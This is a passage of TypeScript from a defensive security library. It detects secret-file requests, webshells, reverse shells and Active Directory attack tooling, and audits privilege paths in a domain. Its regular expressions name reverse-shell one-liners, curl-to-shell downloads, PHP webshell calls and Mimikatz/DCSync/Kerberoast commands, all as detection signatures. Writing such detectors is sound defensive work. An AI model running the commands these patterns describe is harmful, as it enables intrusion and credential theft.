  return { ok: score < 50, score, issues };
}
// Gitrob-style sensitive-file exposure: Gitrob flagged sensitive files
// sitting in public repos by filename. Here the same idea defends your own
// site (secret-file paths blocked at the proxy) and audits your own repo
// file list before publish. It never scans other people's repositories.
const SECRET_FILE_PATH = /(?:^|\/)(?:\.env(?:\.[^/]*)?|\.envrc|\.git(?:\/.*|$)|\.aws(?:\/.*|$)|\.ssh(?:\/.*|$)|\.gnupg(?:\/.*|$)|\.npmrc|\.pypirc|\.netrc|\.dockercfg|\.docker(?:\/.*|$)|\.bash_history|\.zsh_history|\.mysql_history|\.psql_history|\.rediscli_history|\.DS_Store|Thumbs\.db|id_rsa|id_ed25519|id_ecdsa|credentials(?:\.json)?|service[-_]?account[^/]*\.json|firebase-adminsdk[^/]*\.json|google-services\.json|GoogleService-Info\.plist|terraform\.tfstate(?:\.backup)?|[^/]+\.tfvars(?:\.json)?|\.terraform(?:\/.*|$)|kubeconfig|\.kube(?:\/.*|$)|wp-config\.php|config\.php|web\.config|appsettings(?:\.[^/]*)?\.json|database\.ya?ml|settings\.py|secrets?\.(?:json|ya?ml|toml|env)|vault\.ya?ml|\.vault-token|\.htpasswd|shadow|passwd|wallet\.dat|[^/]*(?:backup|dump|site|www|public_html|database)[^/]*\.(?:zip|tar|gz|7z|rar)|[^/]*(?:seed[-_ ]?phrase|mnemonic|private[-_]?key|api[-_]?key|access[-_]?token|auth[-_]?token|password|passwd|credential|secret)[^/]*\.[a-z0-9]+|[^/]+\.(?:pem|key|p12|pfx|keystore|jks|mobileprovision|p8|ovpn|kdbx|sql|bak|backup|dump|sqlite3?|db|mdb|accdb))(?:\/.*)?$/i;
const SENSITIVE_FILENAME = /(?:password|passwd|secret|credential|private|token|api[-_]?key|backup|dump|admin|config|database|db[-_]?dump|keystore|wallet|seed|mnemonic|auth|login|payroll|tax|passport|bank)/i;
export function auditSensitiveFiles(paths: string[]):
  { ok: boolean; findings: { path: string; severity: "high" | "medium";
    reason: string }[] } {
  const findings: { path: string; severity: "high" | "medium";
    reason: string }[] = [];
  for (const raw of (paths ?? []).slice(0, 10_000)) {
    const path = String(raw || "").replace(/\\/g, "/");
    if (!path) continue;
    const base = path.split("/").pop() ?? path;
    if (SECRET_FILE_PATH.test("/" + path)) {
      findings.push({ path, severity: "high",
        reason: "sensitive file that should never be public/served" });
    } else if (SENSITIVE_FILENAME.test(base) &&
        /\.(?:json|ya?ml|toml|ini|cfg|conf|env|txt|csv|xlsx?|zip|tar|gz|7z|rar)$/i.test(base)) {
      findings.push({ path, severity: "medium",
        reason: "sensitive-sounding filename — check contents before publishing" });
    } else if (/\.(?:zip|tar|gz|7z|rar)$/i.test(base) &&
        /(?:backup|dump|site|www|public_html|database)/i.test(base)) {
      findings.push({ path, severity: "medium",
        reason: "archive that may contain a site/database backup" });
    }
  }
  return { ok: findings.length === 0, findings };
}
// Backdoor-access secret exposure: a planted webshell/backdoor is how
// secrets get read out of a site (.env, config, database) after the first
// break-in. This layer blocks known backdoor filenames/paths and backdoor
// payload patterns at your own proxy, and audits your own file list for
// planted shells. Detection only — it never uses, tests or improves a shell.
const BACKDOOR_PATH = /(?:^|\/)(?:shell|cmd|backdoor|webshell|c99|r57|wso|alfa|bypasser|uploader|filemanager|fm|adminer|phpinfo|info|test|debug|console|terminal|eval|exec|system|passthru|pwn|hack|exploit|rootkit|keylogger|stealer|grabber|dumper|admin[-_]?shell|wp[-_]?shell|shell[-_]?\w*|cmd[-_]?\w*)\.(?:php\d?|phtml|asp|aspx|jsp|jspx|cfm|pl|cgi|py|rb|sh|bash|exe|dll)$/i;
const BACKDOOR_DIR = /(?:^|\/)(?:\.hidden|\.backdoor|backdoor|webshell|c99|r57|wso|alfa|uploads?\/\.|tmp\/\.|cache\/\.)(?:\/|$)/i;
export function inspectBackdoorPayload(text: string):
  { score: number; reasons: string[] } {
  const body = String(text || "").slice(0, 262_144);
  const lower = body.toLowerCase();
  const reasons: string[] = [];
  let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(lower)) { score += points; reasons.push(reason); }
  };
  hit(/\b(?:eval|assert|create_function)\s*\([^)]{0,120}(?:base64_decode|gzinflate|str_rot13|\$_(?:get|post|request|cookie|files))/,
    90, "eval of decoded/request data (webshell pattern)");
  hit(/\b(?:system|shell_exec|passthru|exec|popen|proc_open)\s*\(\s*\$_(?:get|post|request|cookie)/,
    90, "command execution from request data (webshell pattern)");
  hit(/\bpreg_replace\s*\([^)]{0,80}\/e["']/, 80, "preg_replace /e code execution");
  hit(/\bmove_uploaded_file\s*\([^)]{0,120}\$_(?:files|get|post|request)/,
    60, "upload handling from request data");
  hit(/\b(?:file_get_contents|readfile|fopen|include|require)(?:_once)?\s*\([^)]{0,80}(?:\.env|config|credentials|\/etc\/passwd|wp-config)/,
    85, "backdoor reading secret/config files");
  hit(/\b(?:base64_decode|gzinflate|gzuncompress|str_rot13)\s*\([^)]{0,80}["'][a-z0-9+/=]{40,}["']/,
    60, "encoded payload decoded at runtime");
  hit(/\b(?:c99|r57|wso shell|alfa shell|bypasser|webshell|backdoor|rootkit|keylogger)\b/,
    70, "known backdoor/webshell terminology");
  hit(/\b\$_(?:get|post|request|cookie)\s*\[\s*["'](?:cmd|command|shell|exec|eval|pass|password|key)["']\s*\]/,
    70, "backdoor command parameter pattern");
  return { score: Math.min(score, 100), reasons };
}
export function auditBackdoorFiles(paths: string[]):
  { ok: boolean; findings: { path: string; severity: "high" | "medium";
    reason: string }[] } {
  const findings: { path: string; severity: "high" | "medium";
    reason: string }[] = [];
  for (const raw of (paths ?? []).slice(0, 10_000)) {
    const path = String(raw || "").replace(/\\/g, "/");
    if (!path) continue;
    if (BACKDOOR_PATH.test("/" + path) || BACKDOOR_DIR.test("/" + path)) {
      findings.push({ path, severity: "high",
        reason: "known backdoor/webshell filename or hidden shell directory" });
    } else if (/(?:^|\/)(?:uploads?|images?|media|cache|tmp)\/[^/]+\.(?:php\d?|phtml|asp|aspx|jsp|jspx|cgi|pl|sh|exe|dll)$/i.test("/" + path)) {
      findings.push({ path, severity: "high",
        reason: "executable file inside an uploads/media/cache folder" });
    } else if (/^\.[^/]+$/.test(path.split("/").pop() ?? "") &&
        !/^\.(?:gitignore|gitattributes|gitleaks\.toml|editorconfig|npmrc|env\.example)$/i.test(path.split("/").pop() ?? "")) {
      findings.push({ path, severity: "medium",
        reason: "hidden file — check it belongs there" });
    }
  }
  return { ok: findings.length === 0, findings };
}
export function inspectReverseShell(text: string): { score: number; reasons: string[] } {
  const body = String(text || "").slice(0, 262_144);
  const lower = body.toLowerCase();
  const reasons: string[] = [];
  let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(lower)) { score += points; reasons.push(reason); }
  };
  hit(/\b(?:bash|sh|zsh)\s+-i\b[^\n]{0,80}(?:\/dev\/(?:tcp|udp)\/|>&|2>&1)/, 90, "interactive shell to network socket");
  hit(/\/dev\/(?:tcp|udp)\/[^\s/]+\/\d+/, 80, "shell network-device redirection");
  hit(/\b(?:nc|netcat|ncat)\b[^\n]{0,100}\s-(?:e|c)\s+(?:\/bin\/)?(?:sh|bash|cmd)/, 90, "netcat shell execution");
  hit(/\b(?:mkfifo|mknod)\b[^\n]{0,120}\b(?:nc|netcat|ncat)\b/, 85, "named-pipe reverse shell");
  hit(/\bsocat\b[^\n]{0,120}\bexec:/, 85, "socat shell execution");
  hit(/\b(?:python3?|perl|ruby|php)\b[^\n]{0,160}(?:socket|fsockopen|tcpsocket)[^\n]{0,160}(?:connect|dup2|exec|system|shell)/, 85, "script reverse-shell pattern");
  hit(/\bpowershell\b[^\n]{0,180}(?:tcpclient|downloadstring|invoke-expression|\biex\b|net\.sockets)/, 85, "PowerShell remote-shell pattern");
  hit(/\b(?:curl|wget)\b[^\n|]{0,160}\|\s*(?:sudo\s+)?(?:bash|sh|zsh|powershell)\b/, 80, "download piped into shell");
  hit(/\b(?:base64\s+(?:-d|--decode)|frombase64string)\b[^\n|]{0,120}\|\s*(?:bash|sh|powershell)\b/, 80, "encoded payload piped into shell");
  hit(/\bcertutil\b[^\n]{0,120}-urlcache|\bmshta\b[^\n]{0,120}https?:|\brundll32\b[^\n]{0,120}javascript:/, 75, "Windows living-off-the-land download/execute");
  hit(/\bopenssl\s+s_client\b[^\n|]{0,120}\|\s*(?:bash|sh)\b/, 80, "TLS client piped into shell");
  hit(/\b(?:reverse\s+shell|bind\s+shell|shellcode|meterpreter)\b/, 45, "reverse-shell terminology");
  return { score: Math.min(score, 100), reasons };
}
export class SecretShellGuard {
  private options: SecretShellOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0 };
  constructor(options: SecretShellOptions = {},
    alert: Alert = (m) => console.warn("[secret-shell]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) =>
      path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; bodyText?: string }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++;
      return { allow: true, score: 0, reasons: [] };
    }
    const reasons: string[] = [];
    let score = 0;
    let decodedPath = path;
    try { decodedPath = decodeURIComponent(path); } catch { /* keep */ }
    if (SECRET_FILE_PATH.test(decodedPath)) {
      score = Math.max(score, 90);
      reasons.push("secret-file path requested");
    }
    if (BACKDOOR_PATH.test(decodedPath) || BACKDOOR_DIR.test(decodedPath)) {
      score = Math.max(score, 95);
      reasons.push("backdoor/webshell path requested");
    }
    const backdoor = inspectBackdoorPayload(input.bodyText ?? "");
    if (backdoor.score) {
      score = Math.max(score, backdoor.score);
      reasons.push(...backdoor.reasons);
    }
    const shell = inspectReverseShell(input.bodyText ?? "");
    if (shell.score) { score = Math.max(score, shell.score); reasons.push(...shell.reasons); }
    // Secrets in a request body are usually exfiltration or a planted
    // credential — except ordinary auth fields, which Credential Guard owns.
    const secrets = scanForSecrets(input.bodyText ?? "", this.options);
    const strong = secrets.findings.filter((f) =>
      f.type !== "high-entropy secret assignment" && f.type !== "JWT");
    if (strong.length) {
      score = Math.max(score, 80);
      reasons.push("secret material in request body: " +
        [...new Set(strong.map((f) => f.type))].join(", "));
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) {
      this.counts.allowed++;
      return { allow: true, score, reasons };
    }
    this.counts.denied++;
    this.alert(`SECRET/SHELL GUARD blocked ${path} from ${input.ip ?? "?"} ` +
      `(score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) {
      return { block: false, reasons: [] };
    }
    const secrets = scanForSecrets(input.bodyText, { ...this.options, path });
    const shell = inspectReverseShell(input.bodyText);
    const backdoor = inspectBackdoorPayload(input.bodyText);
    const reasons = [
      ...secrets.findings.map((f) => f.type + " in response"),
      ...(shell.score >= 75 ? shell.reasons : []),
      ...(backdoor.score >= 70 ? backdoor.reasons : []),
    ];
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(input.bodyText).digest("hex").slice(0, 12);
    this.alert(`SECRET/SHELL GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ` +
      `${path}: ${[...new Set(reasons)].join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}

// ===== AD PATH GUARD: BloodHound-style privilege-path defence =====
// BloodHound maps how an ordinary account can hop, edge by edge, to Domain
// Admin (group membership, ACL abuse, delegation, sessions, LAPS/gMSA reads).
// This layer defends YOUR OWN Active Directory only: it audits a graph
// export you hand it and reports the shortest paths to Tier 0 with fixes,
// blocks collector/attack tooling patterns aimed at your site, and stops AD
// graph/hash material leaking out in responses. It never collects from,
// enumerates, or attacks a directory, and names in audit output are hashed.
export type AdPathOptions = {
  mode?: "enforce" | "monitor";
  blockScore?: number;
  allowPaths?: string[];          // own AD-admin/audit endpoints, exact prefixes
  allowResponsePaths?: string[];  // genuine AD-export endpoints
  tier0Names?: string[];          // extra Tier 0 group/object names you define
  maxPathHops?: number;           // report paths up to this many hops (default 6)
};
const AD_ATTACK_PATH = /(?:^|\/)(?:sharphound|bloodhound|azurehound|ldapdomaindump|secretsdump|mimikatz|rubeus|powerview|powerup|impacket|kerberoast|asreproast|dcsync|ntds(?:\.dit)?|lsass(?:\.dmp)?|sam\.hive|system\.hive|security\.hive|kirbi|ccache)[^/]*$/i;
export function inspectAdAttackPayload(text: string):
  { score: number; reasons: string[] } {
  const body = String(text || "").slice(0, 262_144);
  const lower = body.toLowerCase();
  const reasons: string[] = [];
  let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(lower)) { score += points; reasons.push(reason); }
  };
  hit(/\b(?:invoke-bloodhound|sharphound(?:\.exe|\.ps1)?|azurehound)\b[^\n]{0,120}(?:-c\s+(?:all|session|loggedon|trusts|acl|container|gpolocalgroup)|--collectionmethod|collectall)/,
    90, "BloodHound/SharpHound collection run");
  hit(/\b(?:bloodhound|sharphound)\b/, 20, "BloodHound collector terminology");
  hit(/\b(?:lsadump::dcsync|drsuapi|getchangesall|replicating directory changes)\b/,
    95, "DCSync directory-replication abuse");
  hit(/\b(?:sekurlsa::|lsadump::sam|privilege::debug|token::elevate|kerberos::golden|kerberos::ptt)\b/,
    95, "Mimikatz credential-theft command");
  hit(/\b(?:rubeus(?:\.exe)?\s+(?:kerberoast|asreproast|harvest|tgtdeleg|s4u|ptt)|getuserspns(?:\.py)?|getnpusers(?:\.py)?|secretsdump(?:\.py)?|ntlmrelayx(?:\.py)?|psexec(?:\.py)?|wmiexec(?:\.py)?|smbexec(?:\.py)?)\b/,
    90, "Kerberoast/AS-REP/relay/remote-exec tooling");
  hit(/\b(?:kerberoasting|asreproasting|as-rep roasting|pass-the-hash|pass-the-ticket|golden ticket|silver ticket|skeleton key|dcshadow)\b/,
    20, "AD attack technique terminology");
  hit(/\b(?:get-domainuser|get-domaingroup|get-domaincomputer|get-domainobjectacl|find-localadminaccess|invoke-aclscanner|get-netlocalgroup|invoke-userhunter)\b/,
    80, "PowerView-style AD enumeration");
  hit(/\bldapsearch\b[^\n]{0,160}(?:serviceprincipalname|msds-allowedtodelegateto|admincount|useraccountcontrol|samaccountname=\*)/,
    75, "LDAP enumeration for roastable/delegating accounts");
  hit(/\b(?:net\s+(?:group|user)\s+["']?domain admins|nltest\s+\/dclist|dsquery\s+(?:user|computer|group)|whoami\s+\/groups[^\n]{0,60}domain)\b/,
    60, "domain-admin/DC discovery command");
  hit(/\b(?:add-domaingroupmember|set-domainobjectacl|add-objectacl|genericall|writedacl|writeowner|forcechangepassword|addallowedtoact|msds-allowedtoactonbehalfofotheridentity)\b[^\n]{0,120}(?:domain admins|enterprise admins|administrators|genericall|writedacl|-targetidentity|-rights)/,
    90, "ACL/group privilege-escalation change");
  hit(/\b(?:msds-allowedtodelegateto|trustedfordelegation|unconstrained delegation|constrained delegation|resource-based constrained delegation|rbcd)\b[^\n]{0,100}(?:set|add|modify|write|delegate|impersonate|s4u)/,
    80, "Kerberos delegation abuse setup");
  hit(/\bmatch\b[^\n]{0,200}shortestpath[^\n]{0,200}(?:domain admins|enterprise admins|tier ?0)/,
    70, "BloodHound attack-path query to Tier 0");
  hit(/\b(?:readlapspassword|ms-mcs-admpwd|mslaps-password|readgmsapassword|msds-managedpassword)\b/,
    70, "LAPS/gMSA password read");
  hit(/\b(?:ntds\.dit|lsass\.dmp|sam hive|\\windows\\ntds\\|vssadmin[^\n]{0,80}shadow[^\n]{0,80}ntds)\b/,
    90, "AD database/LSASS theft pattern");
  return { score: Math.min(score, 100), reasons };
}
const AD_TIER0_NAME = /^(?:domain admins|enterprise admins|schema admins|administrators|domain controllers|enterprise domain controllers|read-only domain controllers|backup operators|account operators|server operators|print operators|group policy creator owners|krbtgt|cert publishers|dnsadmins)$/i;
const AD_EDGE_RISK: Record<string, { weight: number; fix: string }> = {
  dcsync: { weight: 100, fix: "Remove Replicating Directory Changes rights from non-DC principals" },
  getchanges: { weight: 100, fix: "Remove directory-replication rights from non-DC principals" },
  getchangesall: { weight: 100, fix: "Remove directory-replication rights from non-DC principals" },
  genericall: { weight: 95, fix: "Remove GenericAll; grant only the exact right needed" },
  writedacl: { weight: 95, fix: "Remove WriteDacl — it is ownership in disguise" },
  writeowner: { weight: 95, fix: "Remove WriteOwner from non-admin principals" },
  owns: { weight: 90, fix: "Move ownership to a Tier 0 admin group" },
  addmember: { weight: 90, fix: "Restrict who can add members to privileged groups" },
  forcechangepassword: { weight: 90, fix: "Remove password-reset rights over privileged accounts" },
  addallowedtoact: { weight: 90, fix: "Remove RBCD write rights; audit msDS-AllowedToActOnBehalfOfOtherIdentity" },
  allowedtodelegate: { weight: 85, fix: "Remove constrained delegation or scope it to one service, AES only" },
  allowedtoact: { weight: 85, fix: "Remove resource-based constrained delegation entries you did not approve" },
  genericwrite: { weight: 80, fix: "Remove GenericWrite over privileged objects" },
  writeaccountcontrol: { weight: 80, fix: "Remove write access to userAccountControl (delegation flags)" },
  addkeycredentiallink: { weight: 85, fix: "Remove AddKeyCredentialLink (shadow-credential) rights" },
  readlapspassword: { weight: 75, fix: "Scope LAPS password reads to the exact support group per OU" },
  readgmsapassword: { weight: 75, fix: "Scope gMSA password retrieval to the one host/service" },
  sqladmin: { weight: 75, fix: "Remove sysadmin from domain accounts; use local/gMSA service accounts" },
  adminto: { weight: 75, fix: "Remove local admin; use LAPS + just-in-time elevation" },
  executedcom: { weight: 70, fix: "Remove DCOM execution rights from non-admins" },
  psremote: { weight: 70, fix: "Restrict PowerShell remoting to admin jump hosts" },
  canrdp: { weight: 60, fix: "Restrict RDP to tiered admin groups + MFA gateway" },
  hassession: { weight: 65, fix: "Never log Tier 0 admins onto lower-tier machines (tiering)" },
  trustedby: { weight: 55, fix: "Review forest trusts; enable SID filtering / selective auth" },
  gpplink: { weight: 65, fix: "Restrict GPO link/edit rights to Tier 0" },
  contains: { weight: 20, fix: "Check OU delegation does not reach privileged objects" },
  memberof: { weight: 15, fix: "Remove standing membership; use just-in-time privileged access" },
};
function adNodeName(node: any): string {
  return String(node?.name ?? node?.Name ?? node?.properties?.name ??
    node?.properties?.samaccountname ?? node?.id ?? node?.ObjectIdentifier ?? "");
}
function adNodeId(node: any, fallback: string): string {
  return String(node?.id ?? node?.ObjectIdentifier ?? node?.objectid ??
    node?.properties?.objectid ?? adNodeName(node) ?? fallback);
}
function adHash(value: string): string {
  return createHash("sha256").update(value).digest("hex").slice(0, 12);
}
// Audit a BloodHound-style graph export OF YOUR OWN directory that you hand
// in (nodes + edges, or relationships). Finds shortest privilege paths to
// Tier 0 and dangerous account flags, with a fix per edge. Names/ids are
// returned only as short hashes — the report itself is not a roadmap.
export function auditAdPrivilegePaths(input: any, options: AdPathOptions = {}):
  { ok: boolean; score: number; tier0Count: number; nodeCount: number;
    edgeCount: number;
    paths: { fromHash: string; toHash: string; hops: number; edges: string[];
      severity: "critical" | "high" | "medium"; fixes: string[] }[];
    findings: { severity: "critical" | "high" | "medium"; reason: string;
      fix: string; nodeHash?: string }[] } {
  const nodesRaw: any[] = Array.isArray(input?.nodes) ? input.nodes
    : Array.isArray(input?.data) ? input.data : Array.isArray(input) ? input : [];
  const edgesRaw: any[] = Array.isArray(input?.edges) ? input.edges
    : Array.isArray(input?.relationships) ? input.relationships
    : Array.isArray(input?.links) ? input.links : [];
  const nodes = nodesRaw.slice(0, 5000);
  const edges = edgesRaw.slice(0, 20000);
  const extraTier0 = new Set((options.tier0Names ?? []).map((n) => n.toLowerCase()));
  const byId = new Map<string, any>();
  const tier0 = new Set<string>();
  nodes.forEach((node, i) => {
    const id = adNodeId(node, String(i));
    byId.set(id, node);
    const name = adNodeName(node).split("@")[0].trim();
    const props = node?.properties ?? {};
    if (AD_TIER0_NAME.test(name) || extraTier0.has(name.toLowerCase()) ||
        props.tier0 === true || props.isTier0 === true ||
        String(node?.type ?? node?.kind ?? "").toLowerCase() === "domaincontroller") {
      tier0.add(id);
    }
  });
  const adjacency = new Map<string, { to: string; type: string }[]>();
  const findings: { severity: "critical" | "high" | "medium"; reason: string;
    fix: string; nodeHash?: string }[] = [];
  let edgeCount = 0;
  for (const edge of edges) {
    const from = String(edge?.source ?? edge?.from ?? edge?.start ??
      edge?.Source ?? edge?.startNode ?? "");
    const to = String(edge?.target ?? edge?.to ?? edge?.end ??
      edge?.Target ?? edge?.endNode ?? "");
    const type = String(edge?.type ?? edge?.label ?? edge?.relationship ?? "MemberOf");
    if (!from || !to || from === to) continue;
    if (!byId.has(from)) byId.set(from, { id: from, name: from });
    if (!byId.has(to)) byId.set(to, { id: to, name: to });
    const list = adjacency.get(from) ?? [];
    list.push({ to, type });
    adjacency.set(from, list);
    edgeCount++;
    const risk = AD_EDGE_RISK[type.toLowerCase().replace(/[^a-z]/g, "")];
    if (risk && risk.weight >= 90 && tier0.has(to) && !tier0.has(from)) {
      findings.push({ severity: "critical",
        reason: `${type} edge straight into Tier 0`, fix: risk.fix,
        nodeHash: adHash(from) });
    }
  }
  // Dangerous account flags (own-directory hygiene).
  for (const [id, node] of byId) {
    const props = node?.properties ?? {};
    const privileged = tier0.has(id) || props.admincount === true ||
      props.adminCount === 1 || props.highvalue === true;
    const flag = (condition: boolean, severity: "critical" | "high" | "medium",
      reason: string, fix: string) => {
      if (condition) findings.push({ severity, reason, fix, nodeHash: adHash(id) });
    };
    flag(props.unconstraineddelegation === true, "critical",
      "unconstrained Kerberos delegation enabled",
      "Disable unconstrained delegation; use constrained/RBCD scoped to one service, or none");
    flag((props.hasspn === true || props.serviceprincipalnames?.length > 0) && privileged,
      "high", "privileged account is Kerberoastable (has an SPN)",
      "Move services to gMSA with long random passwords; remove SPNs from admin accounts");
    flag(props.dontreqpreauth === true, "high",
      "Kerberos pre-authentication disabled (AS-REP roastable)",
      "Re-enable Kerberos pre-authentication on every account");
    flag(props.passwordneverexpires === true && privileged, "high",
      "privileged password never expires",
      "Expire/rotate privileged passwords; prefer gMSA + vaulted break-glass");
    flag(props.enabled !== false && props.pwdlastset != null &&
      Date.now() - Number(props.pwdlastset) * (Number(props.pwdlastset) < 1e11 ? 1000 : 1) >
        365 * 86_400_000 && privileged, "medium",
      "privileged password older than a year",
      "Rotate privileged passwords at least yearly (krbtgt twice, carefully)");
  }
  // Shortest path from every non-Tier-0 node to Tier 0 (BFS, bounded).
  const maxHops = Math.min(Math.max(options.maxPathHops ?? 6, 1), 10);
  const paths: { fromHash: string; toHash: string; hops: number;
    edges: string[]; severity: "critical" | "high" | "medium";
    fixes: string[] }[] = [];
  for (const start of byId.keys()) {
    if (tier0.has(start) || paths.length >= 50) continue;
    const queue: { id: string; trail: { to: string; type: string }[] }[] =
      [{ id: start, trail: [] }];
    const seen = new Set([start]);
    let found: { to: string; trail: { to: string; type: string }[] } | undefined;
    while (queue.length && !found) {
      const current = queue.shift()!;
      if (current.trail.length >= maxHops) continue;
      for (const edge of adjacency.get(current.id) ?? []) {
        const trail = [...current.trail, edge];
        if (tier0.has(edge.to)) { found = { to: edge.to, trail }; break; }
        if (!seen.has(edge.to)) { seen.add(edge.to); queue.push({ id: edge.to, trail }); }
      }
    }
    if (!found) continue;
    const weights = found.trail.map((e) =>
      AD_EDGE_RISK[e.type.toLowerCase().replace(/[^a-z]/g, "")]?.weight ?? 30);
    const worst = Math.max(...weights);
    paths.push({ fromHash: adHash(start), toHash: adHash(found.to),
      hops: found.trail.length, edges: found.trail.map((e) => e.type),
      severity: found.trail.length <= 2 || worst >= 90 ? "critical"
        : found.trail.length <= 4 || worst >= 70 ? "high" : "medium",
      fixes: [...new Set(found.trail.map((e) =>
        AD_EDGE_RISK[e.type.toLowerCase().replace(/[^a-z]/g, "")]?.fix ??
        "Remove this privilege edge or tier it"))] });
  }
  paths.sort((a, b) => a.hops - b.hops);
  const score = Math.min(100,
    (paths.some((p) => p.severity === "critical") ? 70 : 0) +
    (paths.some((p) => p.severity === "high") ? 20 : 0) +
    findings.filter((f) => f.severity === "critical").length * 10 +
    findings.filter((f) => f.severity === "high").length * 5);
  return { ok: paths.length === 0 && !findings.some((f) => f.severity !== "medium"),
    score, tier0Count: tier0.size, nodeCount: byId.size, edgeCount,
    paths, findings: findings.slice(0, 100) };
}
// Checklist audit of AD hardening settings you paste (JSON or text export of
// your own GPO/DC settings — never passwords). Missing control = finding.
export function auditAdHardening(input: any):
  { ok: boolean; score: number; findings: { severity: "high" | "medium";
    reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "high" | "medium"; reason: string; fix: string }[] = [];
  const check = (present: RegExp, severity: "high" | "medium",
    reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  check(/laps|local administrator password/, "high",
    "no LAPS mentioned — shared local-admin passwords enable lateral movement",
    "Deploy Windows LAPS on every workstation/server, unique per machine");
  check(/protected users/, "high",
    "no Protected Users group for privileged accounts",
    "Put Tier 0 admins in Protected Users (no NTLM/delegation/caching)");
  check(/ldap signing|ldapsign|require signing/, "high",
    "LDAP signing not required — relay to the DC is easier",
    "Require LDAP signing + channel binding on domain controllers");
  check(/smb signing|requiresecuritysignature/, "high",
    "SMB signing not required — NTLM relay risk",
    "Require SMB signing on DCs, servers and workstations");
  check(/ntlm.*(?:restrict|deny|audit)|restrict.*ntlm/, "medium",
    "NTLM not restricted/audited",
    "Audit then restrict NTLM; prefer Kerberos everywhere");
  check(/aes256|aes128|disable rc4|rc4.*(?:off|disabled)/, "medium",
    "Kerberos RC4 may still be allowed (easier Kerberoast cracking)",
    "Prefer AES256/AES128 only; disable RC4 where clients allow");
  check(/gmsa|group managed service/, "medium",
    "no gMSA mentioned for service accounts",
    "Move services to gMSA (long auto-rotated passwords, no SPN on admins)");
  check(/tier(?:ing| 0|ed admin)|privileged access workstation|paw|jump host/, "high",
    "no admin tiering / PAW mentioned — Tier 0 sessions on workstations get stolen",
    "Tier admins (Tier 0/1/2), PAW/jump hosts, never DA logon to workstations");
  check(/krbtgt/, "medium",
    "krbtgt rotation not mentioned",
    "Rotate krbtgt twice on a schedule and after any DC compromise");
  check(/just[- ]in[- ]time|jit|privileged identity management|pim|temporary.*(?:admin|group)/,
    "medium", "standing privileged membership (no just-in-time elevation)",
    "Use just-in-time elevation; remove standing Domain Admins membership");
  const score = Math.min(100, findings.reduce((sum, f) =>
    sum + (f.severity === "high" ? 20 : 10), 0));
  return { ok: !findings.some((f) => f.severity === "high"), score, findings };
}
const AD_LEAK = [
  [/\b[^\s:]{1,64}:\d+:[0-9a-fA-F]{32}:[0-9a-fA-F]{32}:::/, "NTLM hash dump line"],
  [/\bkrbtgt\b[^\n]{0,80}\b[0-9a-fA-F]{32}\b/i, "krbtgt hash material"],
  [/"(?:objectid|ObjectIdentifier)"\s*:\s*"S-1-5-21-[^"]+"[^]{0,400}"aces"\s*:/i,
    "BloodHound graph export (object IDs + ACLs)"],
  [/\b(?:ms-mcs-admpwd|mslaps-password|msds-managedpassword)\b\s*[:=]\s*\S+/i,
    "LAPS/gMSA password value"],
  [/\bntds\.dit\b|\blsass\.dmp\b/i, "AD database/LSASS dump reference"],
] as [RegExp, string][];
export class AdPathGuard {
  private options: AdPathOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0 };
  constructor(options: AdPathOptions = {},
    alert: Alert = (m) => console.warn("[ad-path]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) =>
      path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; bodyText?: string }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++;
      return { allow: true, score: 0, reasons: [] };
    }
    let decodedPath = path;
    try { decodedPath = decodeURIComponent(path); } catch { /* keep */ }
    const attack = inspectAdAttackPayload(input.bodyText ?? "");
    const reasons = [...attack.reasons];
    let score = attack.score;
    if (AD_ATTACK_PATH.test(decodedPath)) {
      score = Math.max(score, 85);
      reasons.push("AD collector/attack-tool path requested");
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) {
      this.counts.allowed++;
      return { allow: true, score, reasons };
    }
    this.counts.denied++;
    this.alert(`AD PATH GUARD blocked ${path} from ${input.ip ?? "?"} ` +
      `(score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) {
      return { block: false, reasons: [] };
    }
    const reasons = AD_LEAK.filter(([pattern]) => pattern.test(input.bodyText))
      .map(([, reason]) => reason + " in response");
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(input.bodyText).digest("hex").slice(0, 12);
    this.alert(`AD PATH GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ` +
      `${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}

